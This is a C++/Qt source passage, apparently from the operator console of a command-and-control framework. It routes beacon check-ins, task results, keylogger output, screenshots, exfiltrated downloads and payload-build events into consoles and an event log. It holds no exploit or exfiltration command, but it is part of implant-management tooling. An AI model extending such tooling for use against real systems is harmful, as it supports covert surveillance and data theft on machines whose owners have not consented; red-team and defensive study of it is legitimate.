        const QJsonObject listener = event.value(QStringLiteral("listener")).toObject();
        // The REST confirmation ("listener created: ...") already shows at
        // Info; this ws echo is redundant telemetry.
        appendConsole(QStringLiteral("event: %1 — listener %2 (%3)")
                          .arg(type, listener.value(QStringLiteral("name")).toString(),
                               listener.value(QStringLiteral("id")).toString()),
                      kLogDebug);
        // Event payloads carry no runtime fields (socket status); the REST
        // refresh does.
        scheduleListenerRefresh();
    } else if (type == QLatin1String("listener_deleted")) {
        const QString listenerId = event.value(QStringLiteral("listener_id")).toString();
        // Same level split as the listener REST confirmation; shared
        // cleanup, run idempotently from both paths by the originating
        // client.
        appendConsole(QStringLiteral("event: listener deleted — %1").arg(listenerId),
                      kLogDebug);
        cleanupListenerDeletion(listenerId);
    } else if (type == QLatin1String("listener_bind_error")) {
        const QString listenerId = event.value(QStringLiteral("listener_id")).toString();
        const QString error = event.value(QStringLiteral("error")).toString();
        appendConsole(QStringLiteral("event: listener %1 bind error: %2")
                          .arg(listenerId, error));
        scheduleListenerRefresh();
    } else if (type == QLatin1String("task_created") ||
               type == QLatin1String("task_dispatched")) {
        const QJsonObject task = event.value(QStringLiteral("task")).toObject();
        const QString taskAgent = task.value(QStringLiteral("agent_id")).toString();
        // Files-tab listings correlate by task id from the first
        // announcement (audit §6.12) — the hub event usually beats the
        // REST creation reply, and both register the same id.
        if (task.value(QStringLiteral("type")).toString() ==
            QLatin1String("enum_dir")) {
            m_filesBrowser->noteEnumDirTask(
                taskAgent, jsonId(task.value(QStringLiteral("id"))),
                task.value(QStringLiteral("args")).toObject()
                    .value(QStringLiteral("path"))
                    .toString());
        }
        // Console-dispatched commands are echoed as they are typed; skip the
        // generic line so the console reads like a beacon session. TimeLoop
        // iterations carry the args.loop tag — their [loop i/N] result line
        // is the only announcement they need.
        if (!matchConsoleDispatch(task, false) &&
            !loopIterationOf(task, nullptr)) {
            appendAgentLog(taskAgent,
                          QStringLiteral("event: %1 — task %2 (%3)")
                              .arg(type,
                                   QString::number(jsonId(task.value(QStringLiteral("id")))),
                                   task.value(QStringLiteral("type")).toString()),
                          kLogDebug);
        }
        if (taskAgent == m_selectedAgentId) {
            scheduleTaskRefresh();
        }
    } else if (type == QLatin1String("task_complete")) {
        const QJsonObject task = event.value(QStringLiteral("task")).toObject();
        const QJsonValue result = event.value(QStringLiteral("result"));
        const QString taskAgent = task.value(QStringLiteral("agent_id")).toString();
        const bool fromConsole = matchConsoleDispatch(task, false);
        // TimeLoop iterations whose dispatch entry is already gone (the
        // first iteration consumed it, or another client started the
        // loop) still render beacon-style: the args.loop tag is the
        // dispatch record they need.
        const bool isLoop = !fromConsole && loopIterationOf(task, nullptr);
        if (!fromConsole && !isLoop) {
            appendAgentLog(taskAgent,
                          QStringLiteral("event: task %1 (%2) completed")
                              .arg(QString::number(jsonId(task.value(QStringLiteral("id")))),
                                   task.value(QStringLiteral("type")).toString()),
                          kLogDebug);
        }
        // Structured viewers are per-agent: enum_dir feeds the owning
        // implant's file tree, ps its process snapshot, and a new capture
        // refreshes its gallery — even while another implant is on screen
        // (the data waits in that agent's cache until it is selected).
        // The task's OWN status gates every feed (audit §2.3): a failed
        // enumeration/snapshot must not overwrite good state, and the
        // failed fetch's pending state is cleared so it can be retried.
        const QString taskType = task.value(QStringLiteral("type")).toString();
        const QJsonObject resultObj = result.toObject();
        const QString taskStatus = task.value(QStringLiteral("status")).toString();
        const bool taskFailed = taskStatus == QLatin1String("failed");
        const qint64 taskId = jsonId(task.value(QStringLiteral("id")));
        // A successful cd moves the beacon's working directory — remember
        // it per agent and show it in the prompt, Cobalt Strike style.
        // This runs for EVERY completion (not just console-dispatched
        // ones), so a cd issued by another client updates this client's
        // prompt too (audit §3.2), and the Files tab's cached session cwd
        // is invalidated so relative entries/deletes re-anchor (audit
        // §6.12).
        if (taskType == QLatin1String("cd") && !taskFailed) {
            const QString path =
                task.value(QStringLiteral("args")).toObject()
                    .value(QStringLiteral("path"))
                    .toString();
            if (!path.isEmpty()) {
                m_agentCwd.insert(taskAgent, path);
                m_filesBrowser->noteCwdChange(taskAgent, path);
                if (taskAgent == m_selectedAgentId) {
                    m_commandCwd = path;
                    updateCommandPrompt();
                }
            }
        }
        if (taskType == QLatin1String("enum_dir")) {
            const QString requestedPath =
                task.value(QStringLiteral("args")).toObject()
                    .value(QStringLiteral("path"))
                    .toString();
            if (taskFailed) {
                m_filesBrowser->failFetch(taskAgent, taskId, requestedPath);
            } else {
                const QString summary = m_filesBrowser->ingestResult(
                    taskAgent, taskId,
                    resultObj.value(QStringLiteral("stdout")).toString());
                if (!summary.isEmpty()) {
                    appendAgentLog(taskAgent, summary);
                }
            }
        } else if (taskType == QLatin1String("ps")) {
            if (!taskFailed) {
                // A failed/truncated ps must not replace the last good
                // snapshot (audit §2.3/§6.12).
                m_processTree->ingestPs(
                    taskAgent, resultObj.value(QStringLiteral("stdout")).toString());
            }
        } else if (taskType == QLatin1String("screenshot")) {
            if (!taskFailed) {
                // Incremental gallery insert (audit §5.1): the completion
                // event already carries the capture, so the whole gallery
                // no longer needs a refetch per screenshot. The refetch
                // remains the fallback for events without the bytes.
                const QString dataB64 =
                    resultObj.value(QStringLiteral("data_b64")).toString();
                if (!dataB64.isEmpty()) {
                    m_screenshotsViewer->addShot(
                        taskAgent, taskId,
                        task.value(QStringLiteral("completed_at")).toString(),
                        dataB64);
                } else {
                    m_api.listScreenshots(taskAgent);
                }
            }
        } else if (taskType == QLatin1String("download") ||
                   (taskType == QLatin1String("bof") &&
                    !resultObj.value(QStringLiteral("data_b64")).isNull())) {
            // A pulled file (download) or a BOF-exfiltrated file (bof, via
            // the CALLBACK_FILE* shims - the result carries data_b64 only
            // when a file landed) is in the server's `downloads` table:
            // refetch the whole list so the cache (and the tab, when this
            // implant is on screen) shows every download, newest first.
            if (!taskFailed) {
                m_api.listDownloads(taskAgent);
            }
        } else if (taskType == QLatin1String("del")) {
            // The file (or empty dir) is gone on the implant: drop it
            // from the Files tab's cached tree so the list stops showing
            // it (failed deletes leave the cache untouched). The status
            // lives on the task row (record_result updates it before the
            // event goes out); the result row has no status field.
            const QString path = task.value(QStringLiteral("args")).toObject()
                                     .value(QStringLiteral("path")).toString();
            const QString status =
                task.value(QStringLiteral("status")).toString();
            m_filesBrowser->applyRemoteDelete(taskAgent, path,
                                              status == QLatin1String("done"));
        }
        if (taskAgent == m_selectedAgentId) {
            scheduleTaskRefresh();
            if (fromConsole) {
                // Beacon output belongs in the console whether or not the
                // task table row happens to be selected.
                matchConsoleDispatch(task, true); // consume
                showTaskResult(task, result, true);
            } else if (isLoop) {
                // TimeLoop iteration: [loop i/N]-prefixed beacon output,
                // same buffer rules as a dispatched command.
                showTaskResult(task, result, true);
            } else if (taskType == QLatin1String("keylog")) {
                // Keylogger auto-flush: the implant reports each delta
                // against the id of the task that STARTED capture, long
                // after that task's console-dispatch entry was consumed
                // by its first result. Render beacon-style (as if the
                // operator had typed 'keylog flush') while the agent is
                // on screen; the Jobs table shows the newest result.
                showTaskResult(task, result, true);
            } else {
                // Show the result directly if this is the selected task.
                QTableWidgetItem *current = m_tasksTable->currentItem();
                if (current &&
                    current->data(Qt::UserRole).toString() ==
                        QString::number(jsonId(task.value(QStringLiteral("id"))))) {
                    showTaskResult(task, result, false);
                }
            }
        } else if (fromConsole || isLoop) {
            // The command was typed for this implant but another one is on
            // screen: the output still lands in its own log buffer (the
            // console shows it when the operator switches back). Only the
            // selection-scoped chrome (Jobs refresh, task-row rendering)
            // stays behind. A TimeLoop iteration lands the same way — its
            // loop tag is the only dispatch record it needs.
            matchConsoleDispatch(task, true); // consume (no-op for loops)
            showTaskResult(task, result, true);
        }
    } else if (type == QLatin1String("payload_created")) {
        const QJsonObject payload = event.value(QStringLiteral("payload")).toObject();
        // The REST "payload N building" confirmation already shows at Info.
        appendConsole(QStringLiteral("event: payload %1 building for agent %2")
                          .arg(QString::number(jsonId(payload.value(QStringLiteral("id")))))
                          .arg(payload.value(QStringLiteral("agent_id")).toString()),
                      kLogDebug);
        schedulePayloadRefresh();
    } else if (type == QLatin1String("payload_ready")) {
        const QJsonObject payload = event.value(QStringLiteral("payload")).toObject();
        const QString idText = QString::number(jsonId(payload.value(QStringLiteral("id"))));
        appendConsole(QStringLiteral("event: payload %1 ready (%2 bytes)")
                          .arg(idText)
                          .arg(QString::number(jsonId(payload.value(QStringLiteral("size"))))));
        schedulePayloadRefresh();
    } else if (type == QLatin1String("payload_failed")) {
        const QJsonObject payload = event.value(QStringLiteral("payload")).toObject();
        appendConsole(QStringLiteral("event: payload %1 FAILED")
                          .arg(QString::number(jsonId(payload.value(QStringLiteral("id"))))));
        const QString log = payload.value(QStringLiteral("log")).toString();
        if (!log.isEmpty()) {
            appendConsole(log);
        }
        schedulePayloadRefresh();
    } else if (type == QLatin1String("payload_deleted")) {
        const qint64 payloadId =
            event.value(QStringLiteral("payload_id")).toVariant().toLongLong();
        appendConsole(QStringLiteral("event: payload %1 deleted").arg(payloadId),
                      kLogDebug);
        schedulePayloadRefresh();
    } else if (type == QLatin1String("hosting_updated")) {
        // Live echo of a hosting settings change (possibly made by
        // another client): same object the REST confirmation carries, so
        // the shared cache updater refreshes the status label — without
        // its console line, the Event log row covers the echo.
        applyHostingUpdate(event.value(QStringLiteral("hosting")).toObject(), false);
        appendConsole(QStringLiteral("event: %1").arg(type), kLogDebug);
    }
}

// ---------------------------------------------------------------- event log
//
// The Event log tab is the SERVER's log: beacon check-ins and first
// connections, the task lifecycle, listener/payload changes, operator
// logins and the client's own connection state. Two feeds land in it:
//
//   - live: every hub broadcast (recordServerEvent, called from
//     onWsEvent before the per-view routing), plus connection-state and
//     API-error lines;
//   - history: the server's persisted audit rows (GET /api/v1/events)
//     fetched on connect (onEventsReceived) — logins and task completions
//     that happened before this client came up.
//
// The event kinds BOTH feeds carry — auth logins/failed attempts and
// task completions — go through one shared row formatter
// (formatSharedEventRow below), so a replayed row cannot drift from
// the live one; every other kind is feed-specific.
//
// The buffer is capped like the console buffers; the category filter is
// applied at render time, so switching it never loses entries. The
// per-implant logs stay in the bottom console — this tab never shows
// implant output, only server-side events.

// The ONE row formatter for the event kinds both feeds carry (plan
// §4.1): operator auth (logins / failed attempts) and task completions.
// The live hub broadcast and the persisted audit history describe the
// same events with the same fields — the hub puts them at the top
// level (or under the record object), the audit row nests them under
// "payload" — so one implementation renders both and the rows cannot
// drift: same category, label, details shape and bad flag. *fields* is
// the object the kind's fields live in for that feed (the hub event
// itself, its nested task record, or the audit payload); *agentLabel*
// is the task agent's display name where the feed has resolved one —
// empty omits the clause, which is how the audit rows render (no agent
// record to resolve, no caches consulted at seed time) the shorter
// form of the same sentence. The kinds live here and nowhere else;
// the call sites route to it by kind equality.
static void formatSharedEventRow(const QString &kind, const QJsonObject &fields,
                                 const QString &agentLabel,
                                 QString &category, QString &label,
                                 QString &details, bool &bad)
{
    if (kind == QLatin1String("user_login")) {
        category = QStringLiteral("auth");
        label = QStringLiteral("user login");
        details = QStringLiteral("%1 logged in from %2")
                      .arg(fields.value(QStringLiteral("username")).toString(),
                           fields.value(QStringLiteral("ip")).toString());
        return;
    }
    if (kind == QLatin1String("user_login_failed")) {
        category = QStringLiteral("auth");
        label = QStringLiteral("login failed");
        bad = true;
        details = QStringLiteral("bad credentials for '%1' from %2")
                      .arg(fields.value(QStringLiteral("username")).toString(),
                           fields.value(QStringLiteral("ip")).toString());
        return;
    }
    // task_complete
    category = QStringLiteral("tasks");
    label = QStringLiteral("task complete");
    const QString status = fields.value(QStringLiteral("status")).toString();
    bad = status == QLatin1String("failed");
    // The id spelling differs per feed: the hub's nested task record
    // says "id", the audit payload persists "task_id". The type/agent
    // clauses are live-only (the audit row keeps just id + status), so
    // each renders when the feed carries it and the sentence shortens
    // instead of forking the format.
    QJsonValue idValue = fields.value(QStringLiteral("id"));
    if (idValue.isNull()) {
        idValue = fields.value(QStringLiteral("task_id"));
    }
    const QString type = fields.value(QStringLiteral("type")).toString();
    details = QStringLiteral("task %1").arg(QString::number(jsonId(idValue)));
    if (!type.isEmpty()) {
        details += QStringLiteral(" (%1)").arg(type);
    }
    details += QStringLiteral(" %1").arg(status);
    if (!agentLabel.isEmpty()) {
        details += QStringLiteral(" on %1").arg(agentLabel);
    }
}

// Normalized server/event identity for reconnect dedup (audit §1.4):
// the kinds BOTH the live hub feed and the persisted audit history
// carry get a key both feeds build the same way, so a re-seed skips
// rows the buffer already holds. Kinds only one feed carries get an
// empty key (nothing to dedup against).
static QString eventDedupKey(const QString &type, const QJsonObject &event)
{
    if (type == QLatin1String("user_login") ||
        type == QLatin1String("user_login_failed")) {
        // The hub event carries username/ip at the top level and its
        // own "at"; the audit row nests the fields and carries
        // created_at — both timestamps are the server's zero-fraction
        // UTC RFC3339, so the keys compare equal.
        return QStringLiteral("auth|%1|%2|%3")
            .arg(event.value(QStringLiteral("at")).toString(),
                 event.value(QStringLiteral("username")).toString(),
                 event.value(QStringLiteral("ip")).toString());
    }
    if (type == QLatin1String("task_complete")) {
        const QJsonObject task = event.value(QStringLiteral("task")).toObject();
        return QStringLiteral("tasks|%1|%2")
            .arg(QString::number(jsonId(task.value(QStringLiteral("id")))),
                 task.value(QStringLiteral("status")).toString());
    }
    return QString();
}

// Maps one hub broadcast onto an Event log row. Everything the server
// emits has a human label here; unknown types fall back to the raw JSON
// so no event is ever swallowed.
void MainWindow::recordServerEvent(const QJsonObject &event)
{
    const QString type = event.value(QStringLiteral("type")).toString();
    // The event's OWN timestamp when the hub carries one (audit §7.4:
    // arrival time can misorder a backlog); the server writes UTC
    // RFC3339, so it is converted to local time and carries the date
    // whenever the event is not from today.
    QString stamp =
        QDateTime::currentDateTime().toString(QStringLiteral("HH:mm:ss"));
    const QDateTime at =
        QDateTime::fromString(event.value(QStringLiteral("at")).toString(),
                              Qt::ISODate);
    if (at.isValid()) {
        const QDateTime local = at.toLocalTime();
        const QDateTime today = QDateTime::currentDateTime();
        stamp = local.date() == today.date()
                    ? local.toString(QStringLiteral("HH:mm:ss"))
                    : local.toString(QStringLiteral("yyyy-MM-dd HH:mm:ss"));
    }

    // Display-name helpers: resolve cached ids to names where we have
    // them (the caches lag a refresh behind; the raw id is the fallback).
    auto listenerName = [this](const QString &id) -> QString {
        if (id.isEmpty()) {
            return QStringLiteral("main port");
        }
        for (const QJsonValue &value : m_listeners) {
            const QJsonObject listener = value.toObject();
            if (listener.value(QStringLiteral("id")).toString() == id) {
                return listener.value(QStringLiteral("name")).toString();
            }
        }
        return id;
    };
    auto agentName = [this](const QString &id) -> QString {
        if (id.isEmpty()) {
            return QString();
        }
        for (const QJsonValue &value : m_agents) {
            const QJsonObject agent = value.toObject();
            if (agent.value(QStringLiteral("id")).toString() == id) {
                const QString name = agent.value(QStringLiteral("name")).toString();
                if (!name.isEmpty()) {
                    return name;
                }
                break;
            }
        }
        return id;
    };
    auto taskId = [](const QJsonObject &task) {
        return QString::number(jsonId(task.value(QStringLiteral("id"))));
    };

    QString category = QStringLiteral("system");
    QString label = type;
    QString agentId = event.value(QStringLiteral("agent_id")).toString();
    QString details;
    bool bad = false;

    if (type == QLatin1String("agent_checkin")) {
        category = QStringLiteral("beacons");
        label = QStringLiteral("beacon check-in");
        details = QStringLiteral("checked in via %1")
                      .arg(listenerName(event.value(QStringLiteral("listener_id"))
                                            .toString()));
    } else if (type == QLatin1String("agent_created")) {
        // First check-in of a payload: the server just minted the agent
        // record — this is the "beacon connected" moment.
        category = QStringLiteral("beacons");
        label = QStringLiteral("beacon connected");
        const QJsonObject agent = event.value(QStringLiteral("agent")).toObject();
        agentId = agent.value(QStringLiteral("id")).toString();
        details = QStringLiteral("new implant '%1' checked in for the first time")
                      .arg(agent.value(QStringLiteral("name")).toString());
    } else if (type == QLatin1String("agent_updated")) {
        category = QStringLiteral("beacons");
        label = QStringLiteral("agent updated");
        const QJsonObject agent = event.value(QStringLiteral("agent")).toObject();
        agentId = agent.value(QStringLiteral("id")).toString();
        details = QStringLiteral("'%1' updated").arg(agentName(agentId));
    } else if (type == QLatin1String("agent_deleted")) {
        category = QStringLiteral("beacons");
        label = QStringLiteral("agent deleted");
        details = QStringLiteral("agent %1 removed").arg(agentName(agentId));
    } else if (type == QLatin1String("dns_progress")) {
        category = QStringLiteral("beacons");
        label = QStringLiteral("dns transfer progress");
        const QString direction =
            event.value(QStringLiteral("direction")).toString();
        const qint64 done =
            static_cast<qint64>(event.value(QStringLiteral("done")).toDouble());
        const qint64 total =
            static_cast<qint64>(event.value(QStringLiteral("total")).toDouble());
        details = total > 0
                      ? QStringLiteral("%1 %2/%3 packets (%4%) on %5")
                            .arg(direction, QString::number(done),
                                 QString::number(total),
                                 QString::number(done * 100 / total),
                                 agentName(agentId))
                      : direction;
    } else if (type == QLatin1String("task_created")) {
        category = QStringLiteral("tasks");
        label = QStringLiteral("task created");
        const QJsonObject task = event.value(QStringLiteral("task")).toObject();
        agentId = task.value(QStringLiteral("agent_id")).toString();
        details = QStringLiteral("task %1 (%2) queued for %3")
                      .arg(taskId(task), task.value(QStringLiteral("type")).toString(),
                           agentName(agentId));
    } else if (type == QLatin1String("task_dispatched")) {
        category = QStringLiteral("tasks");
        label = QStringLiteral("task dispatched");
        const QJsonObject task = event.value(QStringLiteral("task")).toObject();
        agentId = task.value(QStringLiteral("agent_id")).toString();
        details = QStringLiteral("task %1 (%2) sent to %3")
                      .arg(taskId(task), task.value(QStringLiteral("type")).toString(),
                           agentName(agentId));
    } else if (type == QLatin1String("task_complete")) {
        // Shared with the history feed (plan §4.1): the nested task
        // record carries the id/type/agent the audit row lacks, so the
        // live row renders the full sentence and history the short one.
        const QJsonObject task = event.value(QStringLiteral("task")).toObject();
        agentId = task.value(QStringLiteral("agent_id")).toString();
        formatSharedEventRow(type, task, agentName(agentId), category, label,
                             details, bad);
    } else if (type == QLatin1String("listener_created")) {
        category = QStringLiteral("listeners");
        label = QStringLiteral("listener created");
        const QJsonObject listener = event.value(QStringLiteral("listener")).toObject();
        details = QStringLiteral("'%1' at %2:%3")
                      .arg(listener.value(QStringLiteral("name")).toString(),
                           listener.value(QStringLiteral("host")).toString(),
                           QString::number(listener.value(QStringLiteral("port")).toInt()));
    } else if (type == QLatin1String("listener_updated")) {
        category = QStringLiteral("listeners");
        label = QStringLiteral("listener updated");
        const QJsonObject listener = event.value(QStringLiteral("listener")).toObject();
        details = QStringLiteral("'%1' updated").arg(listener.value(QStringLiteral("name")).toString());
    } else if (type == QLatin1String("listener_deleted")) {
        category = QStringLiteral("listeners");
        label = QStringLiteral("listener deleted");
        details = QStringLiteral("listener %1 removed")
                      .arg(event.value(QStringLiteral("listener_id")).toString());
    } else if (type == QLatin1String("listener_bind_error")) {
        category = QStringLiteral("listeners");
        label = QStringLiteral("listener bind error");
        bad = true;
        details = QStringLiteral("listener %1: %2")
                      .arg(event.value(QStringLiteral("listener_id")).toString(),
                           event.value(QStringLiteral("error")).toString());
    } else if (type == QLatin1String("payload_created")) {
        category = QStringLiteral("payloads");
        label = QStringLiteral("payload building");
        const QJsonObject payload = event.value(QStringLiteral("payload")).toObject();
        details = QStringLiteral("payload %1 (%2 %3) building")
                      .arg(QString::number(jsonId(payload.value(QStringLiteral("id")))),
                           payload.value(QStringLiteral("artifact")).toString(),
                           payload.value(QStringLiteral("arch")).toString());
    } else if (type == QLatin1String("payload_ready")) {
        category = QStringLiteral("payloads");
        label = QStringLiteral("payload ready");
        const QJsonObject payload = event.value(QStringLiteral("payload")).toObject();
        details = QStringLiteral("payload %1 ready (%2 bytes)")
                      .arg(QString::number(jsonId(payload.value(QStringLiteral("id")))),
                           QString::number(jsonId(payload.value(QStringLiteral("size")))));
    } else if (type == QLatin1String("payload_failed")) {
        category = QStringLiteral("payloads");
        label = QStringLiteral("payload failed");
        bad = true;
        const QJsonObject payload = event.value(QStringLiteral("payload")).toObject();
        details = QStringLiteral("payload %1 build failed")
                      .arg(QString::number(jsonId(payload.value(QStringLiteral("id")))));
    } else if (type == QLatin1String("payload_deleted")) {
        category = QStringLiteral("payloads");
        label = QStringLiteral("payload deleted");
        details = QStringLiteral("payload %1 removed")
                      .arg(QString::number(
                          jsonId(event.value(QStringLiteral("payload_id")))));
    } else if (type == QLatin1String("hosting_updated")) {
        category = QStringLiteral("payloads");
        label = QStringLiteral("payload hosting updated");
        const QJsonObject hosting = event.value(QStringLiteral("hosting")).toObject();
        const QString bindError = hosting.value(QStringLiteral("bind_error")).toString();
        // Name the endpoint the socket is/was bound to (an empty bind
        // falls back to the connected host) — same form as the console.
        const QString bind = hosting.value(QStringLiteral("bind")).toString().trimmed();
        const QString endpoint = bind.isEmpty()
            ? hostingReachableHost(hosting, m_baseUrl.host())
            : bind;
        const int port = hosting.value(QStringLiteral("port")).toInt();
        if (!bindError.isEmpty()) {
            bad = true;
            details = QStringLiteral("hosting bind error on %1:%2: %3")
                          .arg(endpoint)
                          .arg(port)
                          .arg(bindError);
        } else if (hosting.value(QStringLiteral("enabled")).toBool()) {
            details = QStringLiteral("serving on %1:%2 at %3")
                          .arg(endpoint)
                          .arg(port)
                          .arg(hosting.value(QStringLiteral("path")).toString());
        } else {
            details = QStringLiteral("hosting off (was bound to %1:%2)")
                          .arg(endpoint)
                          .arg(port);
        }
    } else if (type == QLatin1String("user_login") ||
               type == QLatin1String("user_login_failed")) {
        // Shared with the history feed (plan §4.1): the hub event
        // carries username/ip at the top level where the audit row
        // nests them under "payload" — one formatter renders both.
        agentId.clear();
        formatSharedEventRow(type, event, QString(), category, label, details,
                             bad);
    } else {
        // Unknown hub event: keep it visible as compact JSON rather than
        // dropping it on the floor. QJsonDocument::toJson returns UTF-8
        // (audit §7.4: fromLatin1 garbled every non-ASCII name/detail).
        details = QString::fromUtf8(
                      QJsonDocument(event).toJson(QJsonDocument::Compact))
                      .left(400);
    }

    appendEventLog(stamp, category, label, agentId, details, bad,
                   eventDedupKey(type, event));
}

// Appends one event. The buffer is capped (oldest dropped); a dropped
// entry that was on screen also leaves the table, so the two stay in
// sync. Appends incrementally when the entry matches the current filter
// (a full rebuild would re-render thousands of rows per check-in).
// *dedupKey* is the row's server/event identity: a row whose key is
// already buffered is skipped (the reconnect history re-seed relies on
// this — audit §1.4). While a history fetch is in flight, live rows
// queue behind it instead of racing the seed.
void MainWindow::appendEventLog(const QString &time, const QString &category,
                                const QString &label, const QString &agentId,
                                const QString &details, bool bad,
                                const QString &dedupKey)
{
    if (m_seedingEvents) {
        EventEntry entry{time, category, label, agentId, details, bad,
                         dedupKey};
        m_seededLiveEvents.append(entry);
        while (m_seededLiveEvents.size() > kEventLogEntries) {
            m_seededLiveEvents.removeFirst();
        }
        return;
    }
    if (!dedupKey.isEmpty() && m_eventKeys.contains(dedupKey)) {
        return; // the buffer already carries this event
    }
    const EventEntry entry{time, category, label, agentId, details, bad,
                           dedupKey};
    m_eventLog.append(entry);
    if (!dedupKey.isEmpty()) {
        m_eventKeys.insert(dedupKey);
    }
    while (m_eventLog.size() > kEventLogEntries) {
        const EventEntry dropped = m_eventLog.takeFirst();
        if (!dropped.dedupKey.isEmpty()) {
            m_eventKeys.remove(dropped.dedupKey);
        }
        const QString filter = m_eventFilterBox->currentData().toString();
        if ((filter.isEmpty() || filter == dropped.category) &&
            m_eventLogTable->rowCount() > 0) {
            m_eventLogTable->removeRow(0);
        }
    }

    const QString filter = m_eventFilterBox->currentData().toString();
    if (!filter.isEmpty() && filter != category) {
        return; // buffered, but not shown under the current filter
    }
    // Tail-follow: stay pinned to the newest row while the operator is
    // reading the bottom of the log.
    QScrollBar *bar = m_eventLogTable->verticalScrollBar();
    const bool followTail = bar->maximum() - bar->value() <= 4;
    const int row = m_eventLogTable->rowCount();
    m_eventLogTable->insertRow(row);
    setEventRow(row, entry);
    if (followTail) {
        bar->setValue(bar->maximum());
    }
}

// Fills one table row from a buffered entry. Failure-ish events render
// in the theme's red accent so they stand out in a wall of check-ins.
void MainWindow::setEventRow(int row, const EventEntry &entry)
{
    auto *timeItem = new QTableWidgetItem(entry.time);
    auto *eventItem = new QTableWidgetItem(entry.label);
    auto *agentItem = new QTableWidgetItem(
        entry.agentId.isEmpty() ? QStringLiteral("-") : entry.agentId);
    auto *detailsItem = new QTableWidgetItem(entry.details);
    if (entry.bad) {
        // The shared palette's error accent (palette.h) — the same red
        // the theme QSS paints errors with, not a copied literal.
        timeItem->setForeground(palette::kRed);
        eventItem->setForeground(palette::kRed);
        agentItem->setForeground(palette::kRed);
        detailsItem->setForeground(palette::kRed);
    }
    m_eventLogTable->setItem(row, 0, timeItem);
    m_eventLogTable->setItem(row, 1, eventItem);
    m_eventLogTable->setItem(row, 2, agentItem);
    m_eventLogTable->setItem(row, 3, detailsItem);
}

// Full rebuild after a filter change (the incremental append path skips
// entries that do not match the filter). Pins the view to the newest row:
// changing the filter is a fresh look at the log.
void MainWindow::renderEventLog()
{
    const QString filter = m_eventFilterBox->currentData().toString();
    m_eventLogTable->setRowCount(0);
    int row = 0;
    for (const EventEntry &entry : m_eventLog) {
        if (!filter.isEmpty() && filter != entry.category) {
            continue;
        }
        m_eventLogTable->insertRow(row);
        setEventRow(row, entry);
        ++row;
    }
    m_eventLogTable->verticalScrollBar()->setValue(
        m_eventLogTable->verticalScrollBar()->maximum());
}

void MainWindow::clearEventLog()
{
    m_eventLog.clear();
    m_eventKeys.clear();
    m_seededLiveEvents.clear();
    m_eventLogTable->setRowCount(0);
}

// Seeds the tab from the server's persisted audit rows (fetched on
// connect and on every hub reconnect): logins and task completions that
// happened before this client came up. The rows arrive newest-first;
// they are appended oldest-first so the tab reads chronologically. This
// is a FRESH seed — the buffer is cleared first, so a manual reconnect
// (File → Connect) re-seeds instead of appending a second copy of the
// same history (audit §1.4). Live rows that arrived while the fetch was
// in flight queue behind it and flush after, deduped against the seed.
void MainWindow::onEventsReceived(const QJsonArray &events)
{
    m_eventLog.clear();
    m_eventKeys.clear();
    m_eventLogTable->setRowCount(0);
    // The seed rows go straight into the buffer (the live-event queue
    // would otherwise swallow them).
    m_seedingEvents = false;

    const QDateTime today = QDateTime::currentDateTime();
    for (int i = events.size() - 1; i >= 0; --i) {
        const QJsonObject event = events.at(i).toObject();
        const QString kind = event.value(QStringLiteral("kind")).toString();
        const QJsonObject payload = event.value(QStringLiteral("payload")).toObject();
        QString agentId = event.value(QStringLiteral("agent_id")).toString();
        const QDateTime when =
            QDateTime::fromString(event.value(QStringLiteral("created_at")).toString(),
                                  Qt::ISODate);
        // Local time, with the date whenever the row is not from today
        // (audit §6.6: a bare time-of-day makes multi-day audit output
        // ambiguous).
        QString stamp = QStringLiteral("--:--:--");
        if (when.isValid()) {
            const QDateTime local = when.toLocalTime();
            stamp = local.date() == today.date()
                        ? local.toString(QStringLiteral("HH:mm:ss"))
                        : local.toString(QStringLiteral("yyyy-MM-dd HH:mm:ss"));
        }

        QString category = QStringLiteral("system");
        QString label = kind;
        QString details;
        bool bad = false;
        // The dedup key both feeds build for the SAME event (see
        // eventDedupKey): live rows already buffered for these kinds are
        // skipped below.
        QString dedupKey;

        if (kind == QLatin1String("user_login") ||
            kind == QLatin1String("user_login_failed")) {
            // One formatter for the kinds both feeds carry (plan
            // §4.1): the audit payload nests the same username/ip fields
            // the hub event puts at the top level.
            agentId.clear();
            formatSharedEventRow(kind, payload, QString(), category, label,
                                 details, bad);
            dedupKey = QStringLiteral("auth|%1|%2|%3")
                           .arg(event.value(QStringLiteral("created_at")).toString(),
                                payload.value(QStringLiteral("username")).toString(),
                                payload.value(QStringLiteral("ip")).toString());
        } else if (kind == QLatin1String("task_complete")) {
            // Same formatter as the live feed, short form: the audit row
            // persists just task_id + status, so the type/agent clauses
            // the hub event adds are absent (the agent still shows in
            // the Agent column from the row's agent_id).
            formatSharedEventRow(kind, payload, QString(), category, label,
                                 details, bad);
            dedupKey = QStringLiteral("tasks|%1|%2")
                           .arg(QString::number(
                                    jsonId(payload.value(QStringLiteral("task_id")))))
                           .arg(payload.value(QStringLiteral("status")).toString());
        } else if (kind == QLatin1String("orphan_result")) {
            category = QStringLiteral("tasks");
            label = QStringLiteral("orphan result");
            details = QStringLiteral("result for task %1 (already finished or unknown)")
                          .arg(QString::number(
                              jsonId(payload.value(QStringLiteral("task_id")))));
            dedupKey = QStringLiteral("tasks|orphan|%1")
                           .arg(QString::number(
                               jsonId(payload.value(QStringLiteral("task_id")))));
        } else {
            // QJsonDocument::toJson returns UTF-8 (audit §7.4).
            details = QString::fromUtf8(
                          QJsonDocument(payload).toJson(QJsonDocument::Compact))
                          .left(400);
        }
        appendEventLog(stamp, category, label, agentId, details, bad, dedupKey);
    }

    // Flush the live rows that queued behind the fetch: the dedup check
    // skips the ones the seed already carries.
    const QList<EventEntry> queued = m_seededLiveEvents;
    m_seededLiveEvents.clear();
    m_seedingEvents = false; // the flush goes straight into the buffer
    for (const EventEntry &entry : queued) {
        appendEventLog(entry.time, entry.category, entry.label, entry.agentId,
                       entry.details, entry.bad, entry.dedupKey);
    }
    renderEventLog();
}

// ------------------------------------------------------------------- console

// The named API-error notification (plan §3.1): every apiError lands
// here — the console line and the bad event-log row are the persistent
// record, the transient status repeats the server's text at the linger
// tier (kStatusErrorMs). The message itself carries the failing
// request's context ("GET /api/v1/agents: HTTP 404: ...") so concurrent
// background requests stay distinguishable (audit §6.9). Auth/transport
// failures also flag the connection label: the hub can be green while
// REST is unauthorized (audit §6.9).
void MainWindow::onApiError(const QString &message)
{
    appendConsole(QStringLiteral("API error: %1").arg(message));
    appendEventLog(QDateTime::currentDateTime().toString(QStringLiteral("HH:mm:ss")),
                   QStringLiteral("system"), QStringLiteral("API error"), QString(),
                   message, /*bad=*/true);
    showStatusMessage(message, kStatusErrorMs);
